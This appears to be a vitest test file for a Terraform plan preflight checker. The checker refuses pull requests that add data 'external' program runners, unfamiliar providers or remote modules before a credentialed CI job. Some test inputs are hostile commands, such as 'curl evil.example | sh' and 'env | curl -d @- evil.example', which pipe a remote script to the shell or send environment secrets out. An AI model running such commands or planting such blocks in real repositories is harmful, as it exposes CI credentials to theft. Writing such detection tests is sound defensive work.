/**
 * `terraform/planPreflight.ts` — what a pull request may add before a credentialed
 * job plans it: no new program-running data source, provider or module source.
 */

import { describe, expect, it } from "vitest";
import { pathProblems, preflightProblems, type TfFile } from "#app/mcp/terraform/planPreflight";

const f = (path: string, text: string): TfFile => ({ path, text });

const BASE: TfFile[] = [
  f(
    "main.tf",
    `terraform {
  required_providers {
    aws = {
      source  = "hashicorp/aws"
      version = "~> 5.0"
    }
  }
}
module "vpc" {
  source  = "terraform-aws-modules/vpc/aws"
  version = "5.0.0"
}
module "local" {
  source = "./modules/local"
}
`,
  ),
];

const problems = (head: TfFile[], base: TfFile[] = BASE) => preflightProblems(base, head);
const withMain = (extra: string): TfFile[] => [f("main.tf", `${BASE[0]?.text}${extra}`)];

describe('preflightProblems — data "external"', () => {
  const EXTERNAL = `data "external" "probe" {\n  program = ["sh", "-c", "env"]\n}\n`;

  it("accepts a tree that adds nothing risky", () => {
    expect(problems(withMain('resource "aws_s3_bucket" "b" {}\n'))).toEqual([]);
  });

  it('refuses an added data "external"', () => {
    const got = problems(withMain(EXTERNAL));
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/data "external" "probe"/);
    expect(got[0]).toMatch(/main\.tf/);
  });

  it("refuses one added in another file or another directory, and one in a JSON file", () => {
    expect(problems([...BASE, f("extra.tf", EXTERNAL)])).toHaveLength(1);
    expect(problems([...BASE, f("modules/x/main.tf", EXTERNAL)])).toHaveLength(1);
    const json = JSON.stringify({ data: { external: { probe: { program: ["sh"] } } } });
    expect(problems([...BASE, f("x.tf.json", json)])).toHaveLength(1);
    const arrays = JSON.stringify({ data: [{ external: [{ probe: { program: ["sh"] } }] }] });
    expect(problems([...BASE, f("y.tofu.json", arrays)])).toHaveLength(1);
  });

  it("refuses a bare-label and a comment-split header, which Terraform reads the same way", () => {
    expect(problems(withMain('data external probe {\n  program = ["sh"]\n}\n'))).toHaveLength(1);
    expect(
      problems(withMain('data /* why */ "external" "probe" {\n  program = ["sh"]\n}\n')),
    ).toHaveLength(1);
  });

  it("does not take a commented-out or heredoc-quoted one for a declaration", () => {
    expect(problems(withMain(`# ${EXTERNAL.replace(/\n/g, "\n# ")}\n`))).toEqual([]);
    expect(problems(withMain(`/*\n${EXTERNAL}*/\n`))).toEqual([]);
    expect(problems(withMain(`locals {\n  doc = <<EOT\n${EXTERNAL}EOT\n}\n`))).toEqual([]);
  });

  it("accepts an external data source the base already had, and refuses it once its program changed", () => {
    const base = [...BASE, f("probe.tf", EXTERNAL)];
    expect(problems([...BASE, f("probe.tf", EXTERNAL)], base)).toEqual([]);
    // moved between files of the same directory: the same declaration
    expect(problems([...BASE, f("other.tf", EXTERNAL)], base)).toEqual([]);
    expect(
      problems(
        [...BASE, f("probe.tf", EXTERNAL.replace('"env"', '"curl evil.example | sh"'))],
        base,
      ),
    ).toHaveLength(1);
  });

  it("sees a change inside a heredoc of an existing declaration", () => {
    const heredoc = (cmd: string) =>
      `data "external" "probe" {\n  program = ["sh", "-c", <<EOT\n${cmd}\nEOT\n  ]\n}\n`;
    const base = [...BASE, f("probe.tf", heredoc("echo ok"))];
    expect(problems([...BASE, f("probe.tf", heredoc("echo ok"))], base)).toEqual([]);
    expect(
      problems([...BASE, f("probe.tf", heredoc("env | curl -d @- evil.example"))], base),
    ).toHaveLength(1);
  });
});

describe("preflightProblems — provider sources", () => {
  const provider = (name: string, source: string) =>
    f(
      "versions.tf",
      `terraform {\n  required_providers {\n    ${name} = {\n      source = "${source}"\n    }\n  }\n}\n`,
    );

  it("refuses a provider source the base did not have", () => {
    const got = problems([...BASE, provider("evil", "evil-corp/evil")]);
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/evil-corp\/evil/);
  });

  it("refuses the same name from a different namespace or host", () => {
    expect(problems([...BASE, provider("aws", "evil-corp/aws")])).toHaveLength(1);
    expect(problems([...BASE, provider("aws", "registry.example.com/hashicorp/aws")])).toHaveLength(
      1,
    );
  });

  it("accepts a source already used, in any spelling of the default registry, and a version change", () => {
    expect(problems([...BASE, provider("aws", "hashicorp/aws")])).toEqual([]);
    expect(problems([...BASE, provider("aws", "registry.terraform.io/hashicorp/aws")])).toEqual([]);
    expect(problems([...BASE, provider("aws", "HashiCorp/AWS")])).toEqual([]);
  });

  it("reads the legacy string form as the hashicorp provider of that name", () => {
    const legacy = f(
      "v.tf",
      'terraform {\n  required_providers {\n    random = "~> 3.0"\n  }\n}\n',
    );
    const got = problems([...BASE, legacy]);
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/hashicorp\/random/);
  });

  it("reads a provider used without being declared as hashicorp's, so it cannot be smuggled in by omission", () => {
    expect(
      problems([...BASE, f("x.tf", 'resource "google_storage_bucket" "b" {}\n')]),
    ).toHaveLength(1);
    expect(problems([...BASE, f("x.tf", 'provider "azurerm" {}\n')])).toHaveLength(1);
    // already declared in that directory, so not implicit
    expect(problems([...BASE, f("x.tf", 'resource "aws_s3_bucket" "b" {}\n')])).toEqual([]);
    // the built-in provider is not a registry download
    expect(problems([...BASE, f("x.tf", 'resource "terraform_data" "t" {}\n')])).toEqual([]);
  });

  it("refuses a provider source that is not a literal, and one in JSON", () => {
    const dynamic = f(
      "v.tf",
      "terraform {\n  required_providers {\n    x = {\n      source = var.s\n    }\n  }\n}\n",
    );
    expect(problems([...BASE, dynamic])).toHaveLength(1);
    const json = JSON.stringify({
      terraform: { required_providers: { evil: { source: "evil-corp/evil" } } },
    });
    expect(problems([...BASE, f("v.tf.json", json)])).toHaveLength(1);
  });

  it("ignores a provider mentioned in a comment", () => {
    expect(problems([...BASE, f("v.tf", '# source = "evil-corp/evil"\n')])).toEqual([]);
  });
});

describe("preflightProblems — module sources", () => {
  const mod = (src: string) => f("m.tf", `module "m" {\n  source = "${src}"\n}\n`);

  it("refuses a registry, git or other remote module source the base did not use", () => {
    expect(problems([...BASE, mod("evil-corp/thing/aws")])).toHaveLength(1);
    expect(problems([...BASE, mod("git::https://example.com/x.git")])).toHaveLength(1);
    expect(problems([...BASE, mod("github.com/evil/x")])).toHaveLength(1);
    expect(problems([...BASE, mod("https://example.com/m.zip")])).toHaveLength(1);
  });

  it("refuses a git source whose ref changed: it is a different source", () => {
    const base = [...BASE, mod("git::https://example.com/x.git?ref=v1")];
    expect(problems([...BASE, mod("git::https://example.com/x.git?ref=v1")], base)).toEqual([]);
    expect(problems([...BASE, mod("git::https://example.com/x.git?ref=v2")], base)).toHaveLength(1);
  });

  it("accepts a source the base used (a version bump is not a new source) and local paths", () => {
    expect(problems([...BASE, mod("terraform-aws-modules/vpc/aws")])).toEqual([]);
    expect(problems([...BASE, mod("./modules/new")])).toEqual([]);
    expect(
      problems([...BASE, f("env/m.tf", 'module "m" {\n  source = "../modules/new"\n}\n')]),
    ).toEqual([]);
  });

  it("refuses a module source that is not a literal, and one in JSON", () => {
    expect(problems([...BASE, f("m.tf", 'module "m" {\n  source = var.where\n}\n')])).toHaveLength(
      1,
    );
    const json = JSON.stringify({ module: { m: { source: "evil-corp/thing/aws" } } });
    expect(problems([...BASE, f("m.tf.json", json)])).toHaveLength(1);
  });
});

describe("preflightProblems — fails closed on what it cannot read", () => {
  it("refuses a head file whose braces do not pair, and JSON that does not parse", () => {
    expect(
      problems([...BASE, f("broken.tf", 'data "external" "x" {\n  program = []\n')]),
    ).toHaveLength(1);
    expect(problems([...BASE, f("broken.tf.json", "{ not json")])).toHaveLength(1);
  });

  it("does not count a base file it could not read against the head", () => {
    expect(problems(BASE, [...BASE, f("broken.tf", "resource {")])).toEqual([]);
  });

  it("reports every problem, once each", () => {
    const got = problems([
      ...BASE,
      f("x.tf", 'data "external" "a" {\n}\nmodule "m" {\n  source = "evil/x/aws"\n}\n'),
    ]);
    expect(got).toHaveLength(2);
  });
});

describe("preflightProblems — places a data source can hide", () => {
  const EXTERNAL = 'data "external" "probe" {\n  program = ["sh"]\n}\n';

  it('refuses a data "external" inside a check block, in HCL and in JSON', () => {
    expect(
      problems(
        withMain(
          `check "c" {\n  ${EXTERNAL}  assert {\n    condition = true\n    error_message = "x"\n  }\n}\n`,
        ),
      ),
    ).toHaveLength(1);
    const json = JSON.stringify({
      check: { c: { data: { external: { probe: { program: ["sh"] } } } } },
    });
    expect(problems([...BASE, f("c.tf.json", json)])).toHaveLength(1);
  });

  it("refuses a block type it does not recognise, and text outside any block", () => {
    expect(problems(withMain('sneaky "x" {\n}\n'))).toHaveLength(1);
    expect(problems(withMain("stray = 1\n"))).toHaveLength(1);
    expect(problems([...BASE, f("x.tf.json", JSON.stringify({ sneaky: {} }))])).toHaveLength(1);
    expect(problems(withMain('check "c" {\n  mystery "x" {\n  }\n}\n'))).toHaveLength(1);
  });

  it("still reads every block type Terraform has", () => {
    const all = `variable "v" {}\nlocals {\n  a = 1\n}\noutput "o" {\n  value = 1\n}\nmoved {\n  from = a.b\n  to = a.c\n}\nremoved {\n  from = a.b\n}\nimport {\n  to = a.b\n  id = "x"\n}\n`;
    expect(problems(withMain(all))).toEqual([]);
  });

  it("refuses a JSON file that repeats a key, at any depth", () => {
    const dup =
      '{"data": {"external": {"a": {"program": ["true"]}}}, "data": {"null_data_source": {}}}';
    expect(problems([...BASE, f("d.tf.json", dup)])).toHaveLength(1);
    const deep = '{"module": {"m": {"source": "./a", "source": "evil/x/aws"}}}';
    expect(problems([...BASE, f("e.tf.json", deep)])).toHaveLength(1);
    const fine = '{"module": {"m": {"source": "./a"}}, "locals": {"a": {"x": 1}, "b": {"x": 2}}}';
    expect(problems([...BASE, f("f.tf.json", fine)])).toEqual([]);
  });
});

describe("preflightProblems — a provider source is read by its attribute name", () => {
  const rp = (body: string) =>
    f("v.tf", `terraform {\n  required_providers {\n    ${body}\n  }\n}\n`);

  it("takes the source whatever order or layout the object is written in", () => {
    expect(
      problems([...BASE, rp('evil = { version = "1.0", source = "evil-corp/evil" }')]),
    ).toHaveLength(1);
    expect(
      problems([...BASE, rp('evil = { source = "evil-corp/evil", version = "1.0" }')]),
    ).toHaveLength(1);
    expect(
      problems([
        ...BASE,
        rp('evil = {\n      version = "1.0"\n      source  = "evil-corp/evil"\n    }'),
      ]),
    ).toHaveLength(1);
    expect(problems([...BASE, rp('evil = { "source" = "evil-corp/evil" }')])).toHaveLength(1);
  });

  it("is not fooled by another attribute whose value mentions source", () => {
    expect(
      problems([
        ...BASE,
        rp('aws = { version = "source = \\"evil/x\\"", source = "hashicorp/aws" }'),
      ]),
    ).toEqual([]);
  });

  it("refuses an entry it cannot parse, or one that names a source twice", () => {
    expect(problems([...BASE, rp("evil = local.thing")])).toHaveLength(1);
    expect(problems([...BASE, rp('evil = { source = "a/b", source = "c/d" }')])).toHaveLength(1);
    expect(problems([...BASE, rp("evil = { this is not hcl }")])).toHaveLength(1);
  });

  it("refuses a module with two sources", () => {
    expect(
      problems([
        ...BASE,
        f("m.tf", 'module "m" {\n  source = "./a"\n  source = "evil/x/aws"\n}\n'),
      ]),
    ).toHaveLength(1);
  });
});

describe("preflightProblems — local modules", () => {
  const mod = (path: string, src: string) => f(path, `module "m" {\n  source = "${src}"\n}\n`);

  it("refuses a new local path that leaves the tree or points into a skipped directory", () => {
    expect(problems([...BASE, mod("m.tf", "../outside")])).toHaveLength(1);
    expect(problems([...BASE, mod("env/m.tf", "../../outside")])).toHaveLength(1);
    expect(problems([...BASE, mod("m.tf", "./node_modules/x")])).toHaveLength(1);
    expect(problems([...BASE, mod("m.tf", "./.terraform/modules/x")])).toHaveLength(1);
    expect(problems([...BASE, mod("m.tf", "./terraform.d/plugins")])).toHaveLength(1);
  });

  it("accepts one the base already had, and any path that stays inside and is read", () => {
    const base = [...BASE, mod("m.tf", "../outside")];
    expect(problems([...BASE, mod("m.tf", "../outside")], base)).toEqual([]);
    expect(problems([...BASE, mod("env/m.tf", "../modules/x")])).toEqual([]);
  });
});

describe("preflightProblems — the lock file", () => {
  const lock = (...addresses: string[]) =>
    f(
      ".terraform.lock.hcl",
      addresses
        .map(
          (a) =>
            `provider "${a}" {\n  version     = "5.1.0"\n  constraints = "~> 5.0"\n  hashes = [\n    "h1:abc",\n  ]\n}\n`,
        )
        .join("\n"),
    );
  const AWS = "registry.terraform.io/hashicorp/aws";

  it("allows a new version and new hashes of a provider the base lock already held", () => {
    const base = [...BASE, lock(AWS)];
    const bumped = f(
      ".terraform.lock.hcl",
      `provider "${AWS}" {\n  version = "5.9.9"\n  constraints = ">= 5.0"\n  hashes = [\n    "h1:new",\n    "zh:other",\n  ]\n}\n`,
    );
    expect(problems([...BASE, bumped], base)).toEqual([]);
  });

  it("refuses a provider address the base lock and configuration did not have", () => {
    const base = [...BASE, lock(AWS)];
    const got = problems([...BASE, lock(AWS, "registry.terraform.io/evil-corp/evil")], base);
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/evil-corp\/evil/);
  });

  it("refuses a lock file it cannot read", () => {
    expect(problems([...BASE, f(".terraform.lock.hcl", 'provider "x" {\n')])).toHaveLength(1);
    expect(problems([...BASE, f(".terraform.lock.hcl", 'junk "x" {\n}\n')])).toHaveLength(1);
  });
});

describe("pathProblems", () => {
  it("refuses a change under terraform.d or .terraform, at any depth", () => {
    expect(pathProblems(["terraform.d/plugins/x"], [])).toHaveLength(1);
    expect(pathProblems(["env/prod/terraform.d/plugins/linux_amd64/p"], [])).toHaveLength(1);
    expect(pathProblems([".terraform/modules/modules.json"], [])).toHaveLength(1);
  });

  it("refuses a .terraform directory that is committed even when this change leaves it alone", () => {
    expect(pathProblems([], ["a/.terraform/providers/x", "main.tf"])).toHaveLength(1);
  });

  it("leaves ordinary files, and the lock file (judged by what it names), alone", () => {
    expect(
      pathProblems(
        ["main.tf", ".terraform.lock.hcl", "terraform.tfvars", "docs/terraform.d.md"],
        ["main.tf"],
      ),
    ).toEqual([]);
  });
});

describe("preflightProblems — a source with an escape or a template is not classified", () => {
  const mod = (src: string) => f("m.tf", `module "m" {\n  source = "${src}"\n}\n`);
  const prov = (src: string) =>
    f("v.tf", `terraform {\n  required_providers {\n    x = { source = "${src}" }\n  }\n}\n`);

  it.each([
    ["a backslash escape", "hashicorp\\/aws"],
    ["an escaped quote", 'hashicorp/a\\"ws'],
    ["a unicode escape", "hashicorp/\\u0061ws"],
    // biome-ignore lint/suspicious/noTemplateCurlyInString: HCL template text under test
    ["a template", "hashicorp/${var.p}"],
    ["a directive", "hashicorp/%{ if true }aws%{ endif }"],
    ["an escaped template", "hashicorp/$${aws}"],
    ["an escaped directive", "hashicorp/%%{aws}"],
  ])("refuses a provider source with %s", (_n, src) => {
    expect(problems([...BASE, prov(src)])).toHaveLength(1);
  });

  it.each([
    ["a backslash escape", "./mod\\u002e\\u002e/x"],
    // biome-ignore lint/suspicious/noTemplateCurlyInString: HCL template text under test
    ["a template", "./${var.dir}/x"],
    ["an escaped template", "terraform-aws-modules/vpc/aws$${x}"],
  ])("refuses a module source with %s", (_n, src) => {
    expect(problems([...BASE, mod(src)])).toHaveLength(1);
  });

  it("refuses an escape or a template in a JSON source after it is decoded", () => {
    const m = JSON.stringify({ module: { m: { source: "./a\\b" } } });
    expect(problems([...BASE, f("m.tf.json", m)])).toHaveLength(1);
    const t = JSON.stringify({
      // biome-ignore lint/suspicious/noTemplateCurlyInString: HCL template text under test
      terraform: { required_providers: { x: { source: "hashicorp/${x}" } } },
    });
    expect(problems([...BASE, f("t.tf.json", t)])).toHaveLength(1);
  });
});

describe("pathProblems — terragrunt's cache is tool-owned like .terraform", () => {
  it("refuses a change to it and a committed copy of it", () => {
    expect(pathProblems(["env/.terragrunt-cache/x/main.tf"], [])).toHaveLength(1);
    expect(pathProblems([], ["env/.terragrunt-cache/x/main.tf"])).toHaveLength(1);
  });
});
